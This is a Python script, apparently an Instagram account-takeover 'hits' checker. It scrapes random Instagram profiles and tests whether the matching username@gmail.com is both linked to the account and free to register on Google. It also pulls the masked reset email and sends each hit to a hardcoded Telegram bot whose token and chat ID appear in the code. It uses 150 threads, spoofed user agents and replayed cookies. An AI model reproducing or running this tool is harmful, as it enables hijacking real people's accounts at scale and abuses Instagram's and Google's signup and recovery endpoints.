
import requests
import uuid
import time
import random
import json
import string
import re
import os
import sys
import base64
import secrets
from datetime import datetime
from threading import Thread
from concurrent.futures import ThreadPoolExecutor
import warnings
warnings.filterwarnings("ignore")


R = "\033[91m"
G = "\033[92m"
Y = "\033[93m"
C = "\033[96m"
W = "\033[97m"
B = "\033[1m"
X = "\033[0m"


def loading(text, duration=1.2):
    spinner = ['◐', '◓', '◑', '◒']
    end = time.time() + duration
    i = 0
    while time.time() < end:
        sys.stdout.write(f'\r{C}{spinner[i % 4]} {text}{X}')
        sys.stdout.flush()
        time.sleep(0.1)
        i += 1
    sys.stdout.write('\r' + ' ' * 50 + '\r')

def typing(text, delay=0.02):
    for char in text:
        sys.stdout.write(char)
        sys.stdout.flush()
        time.sleep(delay)
    print()

def clear():
    os.system('clear' if os.name == 'nt' else 'cls')

try:
    print()
    min_followers = int(input(f"{Y}[?] MIN FOLLOWERS {W}➔ {C}"))
except:
    min_followers = 10
    print(f"{Y}[!] Invalid, using default: 10{X}")
    
# ================= INPUT =================
token = (f"8610875409:AAFJLGKR9UBUturNV4jMgo_FrQOvlIWQnQI")
chat_id = (8918550241)

email = None
hits = 0
good = 0
taken = 0
bad = 0
limit = 0
info = {}
session = requests.session()
_session = requests.session()


import os

def display():
    os.system("clear")

    print(f"""
\033[96m══════════════════════════════════
          NOVAL HITS STATS
══════════════════════════════════\033[0m

\033[92m✓ HITS   \033[97m: {hits}
\033[92m✓ GOOD   \033[97m: {good}
\033[91m✗ BAD    \033[97m: {bad}
\033[93m⚠ TAKEN  \033[97m: {taken}
\033[93m⚠ LIMIT  \033[97m: {limit}

\033[96m══════════════════════════════════\033[0m
""")
def UA():
    return f"Instagram {random.randint(100,400)}.0.0.{random.randint(10,99)}.{random.randint(10,999)} Android (25/{random.choice(['7.1.2','8.0.0','9','10','11','12','13'])}; {random.choice(['320dpi','420dpi','450dpi','480dpi','560dpi'])}; {random.choice(['720x1280','1080x1920','1440x2560','2048x2048'])}; Google; {random.choice(['Pixel','Samsung','OnePlus','Xiaomi','Redmi'])}; {random.choice(['sailfish','walleye','marlin','oriole','sunfish'])}; {random.choice(['msm8996','sdm660','exynos8890','mt6768'])}; {random.choice(['en_US','en_GB','hi_IN'])}; {random.randint(100000000,999999999)})"

def fetch_tl():
    while True:
        try:
            url = "https://accounts.google.com/_/signup/validatepersonaldetails"
            params = {'hl': "en-GB", '_reqid': "46000", 'rt': "j"}
            payload = {
                'continue': "https://accounts.google.com/ManageAccount?nc=1",
                'f.req': '["AEThLlw3_SjR2r7ZvRrESUg3K4e9eBWmlOC4rULBmw9UAcZVy1db7ezAlKKPXcOeac71VE9Ducrl",null,null,null,null,0,0,"aesowns","aesowns",null,0,null,1,[],1]',
                'azt': "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
                'cookiesDisabled': "false",
                'deviceinfo': '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
                'gmscoreversion': "null", 'flowName': "GlifWebSignIn",
                'checkConnection': "youtube:301", 'checkedDomains': "youtube",
                'pstMsg': "1", '': ""
            }
            headers = {
                'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Chrome/139.0.0.0 Mobile Safari/537.36",
                'x-same-domain': "1", 'google-accounts-xsrf': "1",
                'origin': "https://accounts.google.com",
                'referer': "https://accounts.google.com/createaccount",
                'Cookie': "__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN"
            }
            response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
            tl_1 = json.loads(response.text[5:])[0][1][2]
            
            url = "https://accounts.google.com/_/signup/validatebasicinfo"
            params = {'hl': "en-GB", 'TL': tl_1, '_reqid': "346000", 'rt': "j"}
            payload = {
                'continue': "https://accounts.google.com/ManageAccount?nc=1",
                'f.req': '["TL:' + tl_1 + '",2015,4,15,2,null,null,0,null,null,0,0]',
                'azt': "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
                'cookiesDisabled': "false",
                'deviceinfo': '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
                'gmscoreversion': "null", 'flowName': "GlifWebSignIn",
                'checkConnection': "youtube:301", 'checkedDomains': "youtube",
                'pstMsg': "1", '': ""
            }
            headers['referer'] = "https://accounts.google.com/signup/v2/birthdaygender?TL=" + tl_1
            response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
            tl = json.loads(response.text[5:])[0][0][4].split("TL:")[1]
            with open("google.txt", "w") as w:
                w.write(tl)
        except:
            pass
        time.sleep(5)

Thread(target=fetch_tl, daemon=True).start()

def lookup(email):
    global bad, good, limit
    url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    device = str(uuid.uuid4())
    family = str(uuid.uuid4())
    android = "android-" + secrets.token_hex(8)
    payload = {
        'params': '{"client_input_params":{"aac":"{\\"aac_init_timestamp\\":' + str(int(time.time())) + ',\\"aacjid\\":\\"' + str(uuid.uuid4()) + '\\",\\"aaccs\\":\\"' + secrets.token_urlsafe(32) + '\\"}","flash_call_permissions_status":{"READ_PHONE_STATE":"PERMANENTLY_DENIED","READ_CALL_LOG":"DENIED","ANSWER_PHONE_CALLS":"DENIED"},"was_headers_prefill_available":0,"network_bssid":null,"sfdid":"","fetched_email_token_list":{},"search_query":"' + email + '","auth_secure_device_id":"","ig_oauth_token":[],"cloud_trust_token":null,"was_headers_prefill_used":0,"sso_accounts_auth_data":[],"encrypted_msisdn":"","device_network_info":null,"text_input_id":"akyuf0:61","zero_balance_state":null,"android_build_type":"release","accounts_list":[],"is_oauth_without_permission":0,"ig_android_qe_device_id":"' + device + '","gms_incoming_call_retriever_eligibility":"client_not_supported","search_screen_type":"email_or_username","is_whatsapp_installed":1,"lois_settings":{"lois_token":""},"ig_vetted_device_nonce":null,"headers_infra_flow_id":"","fetched_email_list":[]},"server_params":{"event_request_id":"' + str(uuid.uuid4()) + '","is_from_logged_out":0,"layered_homepage_experiment_group":null,"device_id":"' + android + '","login_surface":"login_home","waterfall_id":"' + str(uuid.uuid4()) + '","INTERNAL__latency_qpl_instance_id":6.3987980400102E13,"is_platform_login":0,"context_data":"","login_entry_point":"logged_out","INTERNAL__latency_qpl_marker_id":36707139,"family_device_id":"' + family + '","offline_experiment_group":"caa_iteration_v3_perf_ig_4","access_flow_version":"pre_mt_behavior","is_from_logged_in_switcher":0,"qe_device_id":"' + device + '"}}',
        'bk_client_context': '{"bloks_version":"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b","styles_id":"instagram"}',
        'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
    }
    headers = {
        'User-Agent': "Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)",
        'accept-language': "en-IN, en-US",
        'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
        'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
        'x-ig-android-id': android, 'x-ig-app-id': "567067343352427",
        'x-ig-app-locale': "en_IN", 'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
        'x-ig-device-id': device, 'x-ig-family-device-id': family,
        'x-ig-timezone-offset': str(datetime.now().astimezone().utcoffset().total_seconds()),
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
    }
    response = requests.post(url, data=payload, headers=headers, timeout=20)
    if f"{email}" in response.text:
        good += 1
        display()
        check_gmail(email)
    elif 'Sorry, something' in response.text:
        limit += 1
        display()
    else:
        bad += 1
        display()

def check_gmail(email):
    global hits, taken
    usr = email.split("@")[0]
    with open("google.txt", "r") as ys:
        tl = ys.read().strip()
    
    url = "https://accounts.google.com/_/signup/usernameavailability"
    params = {'hl': "en-GB", 'TL': tl, '_reqid': "446000", 'rt': "j"}
    payload = {
        'continue': "https://accounts.google.com/ManageAccount?nc=1",
        'f.req': '["TL:' + tl + '","' + usr + '",0,0,1,null,1,2464]',
        'azt': "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
        'cookiesDisabled': "false",
        'deviceinfo': '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
        'gmscoreversion': "null", 'flowName': "GlifWebSignIn",
        'checkConnection': "youtube:301", 'checkedDomains': "youtube",
        'pstMsg': "1", '': ""
    }
    headers = {
        'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Chrome/139.0.0.0 Mobile Safari/537.36",
        'x-same-domain': "1", 'google-accounts-xsrf': "1",
        'origin': "https://accounts.google.com",
        'referer': "https://accounts.google.com/signup/v2/createusername?TL=" + tl,
        'Cookie': "__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN"
    }
    response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
    if '"gf.uar",1' in response.text:
        hits += 1
        display()
        gmail = get_masked(usr)
        send_to_bot(token, chat_id, gmail, usr, email)
    else:
        taken += 1
        display()

def get_masked(query):
    url = "https://www.instagram.com/api/graphql"
    payload = {
        'variables': '{"params":{"search_query":"' + query + '"}}',
        'doc_id': "26178667145161478",
    }
    headers = {
        'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) Chrome/139.0.0.0",
        'x-ig-app-id': "936619743392459",
        'origin': "https://www.instagram.com",
        'referer': "https://www.instagram.com/accounts/password/reset/",
    }
    response = requests.post(url, data=payload, headers=headers, timeout=20)
    try:
        email = next((i["contact_point"] for i in response.json()["data"]["caa_ar_ig_account_search"]["contact_points"] if i["type"] == "EMAIL"), None)
        return email if email else None
    except:
        return None

def send_to_bot(token, chat_id, gmail, usr, email):
    username = usr
    data = info.get(username, {})
    business = data.get('is_business', 'None')
    followers = data.get('follower_count', 'N/A')
    followings = data.get('following_count', 'N/A')
    posts = data.get('media_count', 0) or 0
    name = data.get('full_name', 'N/A')
    bio = data.get('biography', 'N/A')[:80]
    mail = gmail if gmail else 'None'
    meta = 'True' if posts > 2 else 'False'
    
    content = f"""
✦NOVAL DALLA✦

👤 Username   : @{username}
📛 Name       : {name}
📧 Email      : {username}@gmail.com
🔄 Reset Mail : {mail}

👥 Followers  : {followers}
🔁 Following  : {followings}
📸 Posts      : {posts}
🎯 Meta       : {meta}

📝 Bio        : {bio}
🔗 Profile    : instagram.com/{username}

⚡ @senslessme
"""
    try:
        requests.post(f"https://api.telegram.org/bot{token}/sendMessage?chat_id={chat_id}&text={content}", timeout=20)
    except:
        with open('noval_hits.txt', 'a') as f:
            f.write(content + '\n')

# ================= TOKENS =================
def get_tokens():
    while True:
        try:
            headers = {
                'User-Agent': UA(),
                'x-ig-app-id': "936619743392459",
            }
            response = session.get('https://www.instagram.com/', headers=headers, timeout=20)
            csrf = response.cookies.get('csrftoken', '')
            find = re.search(r'"LSD",\[\],\{"token":"(.*?)"\}', response.text)
            lsd = find.group(1) if find else None
            with open("tokens.txt", "w") as fd:
                fd.write(f"{csrf}|{lsd}")
        except:
            pass
        time.sleep(2)

Thread(target=get_tokens, daemon=True).start()

def load_tokens():
    try:
        with open('tokens.txt', 'r') as file:
            parts = file.read().strip().split("|")
            if len(parts) == 2:
                csrf, lsd = parts
                if csrf and lsd:
                    return csrf, lsd
    except:
        pass
    return "bKPOnxXALzrHjjhgVUSXUWvsJSheI52L", "9CaKjXH_JGbfD4zZaTfZ8a"

# ================= USERNAME SCRAPER =================
def get_usernames():
    global email
    while True:
        csrf, lsd = load_tokens()
        cookies = {'rur': '"HIL\\0545636887483\\0541808136332:01fe43b89fcef61b8a466bfa81acf2b1bbab08f406fc99b1da8b7d889fa68683a3364c43"'}
        headers = {
            'User-Agent': UA(),
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
            'x-ig-app-id': '936619743392459',
            'x-fb-lsd': lsd,
            'x-csrftoken': csrf,
            'origin': 'https://www.instagram.com',
        }
        payload = {
            'lsd': lsd,
            'variables': json.dumps({"userID": random.randint(2500000000, 21254029834), "username": "cristiano"}),
            'doc_id': '7717269488336001',
        }
        try:
            response = session.post('https://www.instagram.com/api/graphql', headers=headers, data=payload, cookies=cookies, timeout=20)
            user_data = response.json().get('data', {}).get('user', {})
            username = user_data.get('username')
            followers = user_data.get('follower_count', 0)
            user_id = user_data.get('pk')
            if username and user_id and followers and followers > min_followers:
                info[username] = user_data
                email = username + '@gmail.com'
                lookup(email)
        except:
            pass

# ================= MAIN =================
print(f"\n{G}[✓] INITIALIZING 150 WORKERS...{X}\n")
display()
time.sleep(1)

with ThreadPoolExecutor(max_workers=150) as executor:
    for _ in range(300):
        executor.submit(get_usernames)